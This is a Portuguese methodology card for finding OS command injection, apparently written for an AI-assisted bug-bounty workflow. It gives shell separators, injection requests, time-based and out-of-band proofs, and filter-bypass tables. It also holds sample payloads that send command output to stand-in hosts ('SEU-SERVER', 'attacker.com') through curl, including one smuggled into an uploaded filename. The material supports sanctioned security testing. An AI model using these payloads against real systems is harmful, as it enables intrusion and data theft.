---
title: RCE — Injeção de comando de SO
tags: [rce, command-injection, shell, metachar, blind, time-based, oob, ifs, escapeshellcmd, unrar]
upstream: hexbrainai.com (HackerOne #591295 Twitter/Pulse, #403417 Semrush, #821962 Razer, #544928 Ubiquiti, #303061 LocalTapiola, #546753 Nextcloud, #768322 Concrete CMS, #666716 ok.ru, #506646 Starbucks)
---

# RCE — injeção de comando de SO

> O input chega a uma chamada de shell (`system`, `exec`, `popen`, `child_process`,
> backticks). A prova é a **saída de um comando seu** ou um **callback** — não o
> erro do shell.

## Quando usar

- Parâmetros que viram argumento de shell: `host`, `ip`, `ping`, `url`, `file`,
  `path`, `name`, `dir`, `format`, `email`, `domain`.
- Ferramentas que o backend invoca: `ping`, `nslookup`, `curl`, `wget`, `unrar`,
  `tar`, `convert`, `ffmpeg`, `git`.
- Você já viu `sh:`/`bash:`/`command not found` na resposta
  (`rce-deteccao-e-metodologia`).

## 1. Metacaracteres e separadores

Injete um destes para encadear um comando. Comece pelos mais "inofensivos" ao
filtro:

```
;   id          (separador)
|   id          (pipe)
||  id          (OR)
&   id          (background/AND)
&&  id          (AND)
`id`            (substituição)
$(id)           (substituição)
%0a id          (newline, quando o filtro só olha a linha)
```

```http
GET /api/ping?host=127.0.0.1;id
GET /api/ping?host=127.0.0.1|id
GET /api/ping?host=127.0.0.1$(id)
```

Caso real (Semrush #403417): upload de "logo" que virava um PostScript processado
por Ghostscript → `%pipe%bash -c '...'` no `OutputFile` = reverse shell. (É
injeção de **argumento em ferramenta**; ver `rce-argument-injection` para o
mecanismo.)

## 2. Blind: time-based e OOB

Quando a saída não volta, prove por tempo ou callback.

```bash
# time-based: meça baseline e injetado
time curl -s "https://ALVO/api/ping?host=127.0.0.1"          # baseline
time curl -s "https://ALVO/api/ping?host=127.0.0.1;sleep%205" # ~+5s = execução

# OOB: comando que faz callback ao seu listener
curl -s "https://ALVO/api/ping?host=127.0.0.1;curl%20https://LISTENER/rce93471"
curl -s "https://ALVO/api/ping?host=127.0.0.1;nslookup%20rce93471.LISTENER"
```

Regras de OOB: caminho **único por entrada**; exija requisição **HTTP** (DNS
sozinho pode ser prefetch); anote o horário.

## 3. Bypass de filtros comuns

| Filtro | Bypass |
|---|---|
| espaço bloqueado | `${IFS}`, `$IFS`, `<`, `%09`, `%0a` |
| `/` bloqueado | `${PATH:0:1}` em bash, ou comando sem path (`id`) |
| `cat`/`id` bloqueados | `ca\t`, `c'a't`, `$'i\x64'`, `printf` |
| ponto-e-vírgula bloqueado | `%0a`, `\|`, `&&`, `$(...)` |
| `curl`/`wget` bloqueados | `busybox wget`, `python3 -c`, `nc`, `nslookup` |
| aspas bloqueadas | `${IFS}` + concatenação, `$'...'` |

Exemplo clássico de `$IFS` (Imgur #212696, argumento de `gm convert`):

```
0 -write |ps${IFS}aux|curl${IFS}http://SEU-SERVER${IFS}-d${IFS}@-
```

## 4. `escapeshellcmd` NÃO basta

`escapeshellcmd` escapa `;|&` mas **não** espaços nem `$`, então `$IFS` +
`-write` passam. Sempre que houver ferramenta com flags (`gm`, `git`, `curl`,
`tar`), teste **argument injection** em vez de só `;` — ver
`rce-argument-injection`.

## 5. Upload → comando (unrar/tar)

Nextcloud Extract (#546753): `exec("unrar x \"".$file."\" -R \"".$dir."\" -o+")`.
O `$file`/`$dir` entram entre aspas, mas o atacante fecha a aspa:

```
nameOfFile=sample.rar"|curl www.attacker.com:443/data?id=$(id|base64)|"
```

Duas etapas: baixar shell para `/tmp` e depois executá-lo. Padrão: sempre que um
upload é processado por `exec`/`system` com o **nome do arquivo** concatenado.

## 6. Serviços de appliance / painéis

- Pulse Secure (Twitter #591295): cadeia pré-auth de leitura de arquivo +
  command injection pós-auth = **RCE pré-auth**.
- Ubiquiti #544928: execução não autenticada → `SYSTEM`.
- LocalTapiola #303061: `bash` command injection em `/system/images`.

Appliance exposto é alvo de alto impacto; confirme versão e o CVE quando possível
(ver `rce-devops-e-middleware`).

## Evidência mínima (`record_finding`)

- `endpoint` + `method` + parâmetro/campo exato + payload.
- `evidence`: saída de `id`/`whoami` **no corpo** ou linha do listener com
  caminho único e timestamp.
- `control_evidence`: mesma entrada sem o comando (só `rce93471`), mostrando que a
  diferença é a injeção; e baseline de tempo para o caso time-based.
- `execution_context`: usuário/host.

## Cobertura (`record_coverage`)

- `separadores` — `;` `|` `&&` `$(...)` testados.
- `blind` — time-based e OOB testados.
- `bypass` — `${IFS}`/encoding necessários?
- `ferramenta` — qual binário executa o input?
- `contexto` — usuário/host/container.

## Falsos positivos e kill signals

- `500`/erro de sintaxe sem saída nem callback → não provado.
- Atraso de `sleep` que é só timeout de rede (repita 2–3x, compare).
- Callback de DNS sem HTTP (pode ser resolver/prefetch).
- O comando é **echo** do input (reflexão), não execução.
- WAF devolve página de bloqueio confundida com "sucesso" (ver `waf-bypass`).

## Orçamento e parada

- `;id` → `sleep` → OOB, nessa ordem; pare no primeiro que confirmar.
- 3 variantes sem sinal → o problema é filtro/sink: volte ao mapa.
- Não use reverse shell para provar; `id` basta.
